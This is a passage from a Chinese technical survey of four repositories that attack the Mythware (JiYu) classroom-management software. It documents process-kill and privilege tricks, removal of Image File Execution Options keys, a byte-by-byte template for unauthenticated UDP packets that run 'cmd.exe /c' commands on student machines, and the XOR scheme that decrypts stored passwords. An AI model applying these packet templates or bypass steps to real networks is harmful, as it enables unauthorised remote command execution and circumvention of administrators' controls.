- 反防杀：`NoTopDomain.py:872-918`（杀 `prochelper64.exe/prochelper32.exe` + `FreeLibrary(LibTDProcHook64/32.dll)`）。
- 防火墙拦截：`NoTopDomain.py:776-807`。
- ntsd 释放：`NoTopDomain.py:449-455`（config UseNTSD → `%TEMP%\ntsd.exe`）。
- 杀进程三方案：`killCurrent`(:1377-1421)/`killFocus`(:1257-1283)——① `ntsd -c q -pn <名>` / `-p <pid>`（0xC00000BB 兜底）② `Tools.KillProcessByThread`（TerminateThread 全线程，绕防杀）③ `TerminateProcess`。
- SYSTEM 启动器：`libs\NTDUIALoader.cpp`（lsass/winlogon 令牌 → CreateProcessWithTokenW；UIAccess：explorer 令牌 + SetTokenInformation(TokenUIAccess=TRUE)）。
- 键盘/鼠标解锁：`libs\NTDTools.cpp` `UnlockKeyboard/UnlockMouse`（WH_KEYBOARD_LL/WH_MOUSE_LL 占位钩子返回 0 + ClipCursor(0)）。
- 窗口隐藏/显示（防截屏注入）：`libs\NTDHider.cpp`/`NTDShower.cpp`（EnumWindows 对本进程窗口 SetWindowDisplayAffinity 0x11/0）、`libs\NTDHide32Runner.cpp`（--pid 注入）。
- 映像劫持解除：`NoTopDomain.py:1320-1338`（枚举 `HKLM\...\Image File Execution Options`，有 debugger 值的子键整键删除）。

### 4.5 机房小助手/传奇/联想
- 机房助手：仅 `HELP.md:129` 一句——解除映像劫持功能"比如学生机房管理助手的禁用 taskkill"，无专门反制模块。
- **传奇/联想：无任何提及。**

### 4.6 杀进程/解除控制手法汇总
- 进程：`studentmain.exe`、`gatesrv.exe`、`masterhelper.exe`、`prochelper64/32.exe`、`explorer.exe`、任意焦点进程。
- 手法：ntsd 调试器附加退出 / 遍历线程 TerminateThread / TerminateProcess；psutil suspend/resume。
- 服务：停 `TDNetFilter`、`TDNetworkFilter`、`TDFileFilter`；开 `MpsSvc`。
- 注册表：`...\e-Learning Class Standard\1.00`（TargetDirectory/UninstallPasswd）、`...\Student`（Knock/Knock1）、IFEO 全删、组策略 HKCU Policies 清零。
- 文件：替换极域目录 `Shutdown.exe` 为空壳 exe。
- 互斥体/计划任务：未使用。

---

## 5. 第 5 项专项结论（机房小助手/传奇/联想）

| 仓库 | 学生机房管理助手(机房助手) | 联想传奇电子教室 | 联想相关 |
|---|---|---|---|
| JiYuTrainer | ❌ 无 | ❌ 无 | ❌ 无 |
| Jiyu_udp_attack | ❌ 无 | ❌ 无 | ❌ 无 |
| MythwareToolkit | ✅ 深度支持（杀进程/停 zmserv/临时密码/DES 密文/守护进程名推算/黑名单规避） | ❌ 无 | ❌ 无 |
| NoTopDomain | ⚠️ 仅提及其 IFEO 禁用 taskkill 的解除 | ❌ 无 | ❌ 无 |

**联想传奇：四个仓库均未提及**（全库 grep 机房/小助手/传奇/联想/助手 确认，仅上述命中）。

---

## 6. 极域协议综合分析（四仓库一致部分）

### 6.1 端口
- 学生端 UDP 监听：**4705**（默认，可 -p/UI 修改）。
- 教师端 UDP 端口（包内声明）：**20000**。
- 学生端 TCP 端口：动态（`netstat -ano`/`GetExtendedTcpTable` 按 StudentMain.exe PID 查）。
- 极域内核设备：`\\.\TDNetFilter`、`\\.\TDKeybd`、`\\.\TDProcHook`、`\\TDFileFilterPort`；服务：`TDNetFilter`、`TDFileFilter`、`TDNetworkFilter`。
- 极域防杀守护进程：`prochelper64.exe`/`prochelper32.exe` + `LibTDProcHook64/32.dll`。

### 6.2 UDP 指令包格式（偏移/hex 模板，三仓库字节一致）
```
偏移    大小  字段
0x00    4    魔数 "DMOC"   44 4D 4F 43
0x04    4    版本/标志     00 00 01 00
0x08    4    DWORD 包长(总长-28)：消息 9E 03 00 00 | 命令 6E 03 00 00 | 重启/关机 2A 02 00 00
0x0C    16    token(随机，学生端不校验)
0x1C    4    教师 UDP 端口 20 4E 00 00 (=20000)
0x20    4    教师 IP（捕获值：消息/重启/关机 c0 a8 50 81=192.168.80.129；命令 c0 a8 64 86=192.168.100.134）
0x24    4    DWORD 包长(总长-41)，与 0x28 重复
0x2C    4    flags：消息 00 08 00 00 | 命令/重启/关机 00 02 00 00
0x30    4    保留 00 00 00 00
0x34    4    指令类型：05=弹消息 0F=执行命令 13=重启 14=关机（重启/关机第4字节为 10）
```
- 弹消息（总长 954=0x3BA）：`0x38` 起 UTF-16LE 文本（索引 56）。
- 执行命令（总长 906=0x38A）：
  - `0x38` `01 00 00 00`；`0x3C` UTF-16LE `C:\Windows\system32\cmd.exe`；
  - `0x23C` UTF-16LE `/c`；`0x242` 起用户命令 UTF-16LE（索引 578）；`0x37C` 尾 `01 00 00 00 01 00 00 00`。
  - JiYuTrainer 变体：命令写 `0x64`（偏移100），教师 IP 为 192.168.80.129。
- 重启/关机（总长 582=0x246）：
  - `0x38` `0f 00 00 00`；`0x3C` `01 00 00 00`；
  - `0x44` 20 字节：`59 65 08 5e 06 5c` + 重启 `cd 91 2f 54` / 关机 `73 51 ed 95` + `a8 60 84 76 a1 8b 97 7b 3a 67`；
  - `0x58` `02 30 00 00`；其余全零。

### 6.3 身份判定 / 伪造源 IP
- **判定逻辑：无**。学生端对 UDP 4705 收到的包不校验源 IP/端口/token（`Jiyu_udp_attack\README.md:5` 原话）。攻击者从任意 IP 直接 `sendto` 即生效，**不存在"伪造源IP"的必要**；包内教师 IP/端口字段是学生端回连教师机的地址，可保持捕获时的旧值不修改。
- 心跳包：四仓库均未实现心跳模板；22 秒为极域"教师离线宽限期"与重放发送间隔。

### 6.4 加密算法
- 极域卸载/解锁密码（`Knock`/`Knock1`，REG_BINARY）：**每 4 字节先 XOR `0x504C4345` 再 XOR `0x454C4350`，隔字节取 ASCII**。三仓库实现一致：
  - `JiYuTrainer\TrainerWorker.cpp:1145-1197`（`UnDecryptJiyuKnock`）
  - `MythwareToolkit\src\mythware.cpp:17-43`
  - `NoTopDomain\libs\NTDTools.cpp`（`GetMythwarePasswordFromRegedit`）
- 老版本明文：`...\e-Learning Class Standard\1.00` 值 `UninstallPasswd` 格式 `Passwd[XXXXXX]`。
- 机房助手密码（仅 MythwareToolkit）：VB6 Rnd 临时密码 + C# DES 密文（见 §3.5）。

---

## 7. 横向对比与结论要点

| 维度 | JiYuTrainer | Jiyu_udp_attack | MythwareToolkit | NoTopDomain |
|---|---|---|---|---|
| 攻击面 | 本机对抗+局域网攻击 | 局域网重放 | 本机对抗+机房助手 | 本机对抗+局域网重放 |
| 权限要求 | 管理员+32位驱动 | 无 | 管理员(建议SYSTEM) | 管理员 |
| 极域版本 | 2010/2015/2016 | 不区分 | 7.4+ | 2015/2016/2021 |
| UDP重放 | ✅(1024B包) | ✅(精确模板) | ❌ | ✅(同模板) |
| 驱动交互 | ✅(自家驱动+TD设备) | ❌ | ✅(TDKeybd/TDNetFilter ioctl) | ✅(TD服务/TDFileFilterPort) |
| API钩子注入 | ✅(mhook全量) | ❌ | ✅(WH_CBT/LL钩子) | ✅(MinHook+NTDHooks) |
| 密码破解 | ✅ | ❌ | ✅ | ✅ |

核心结论：极域学生端的安全模型完全依赖"UDP 无鉴权"这一脆弱点；四仓库的协议模板可互操作，反制手段收敛为三类——UDP 重放、驱动/服务控制码、进程注入钩子；密码算法为双轮 XOR；机房助手仅 MythwareToolkit 深度覆盖；联想传奇无人涉及。
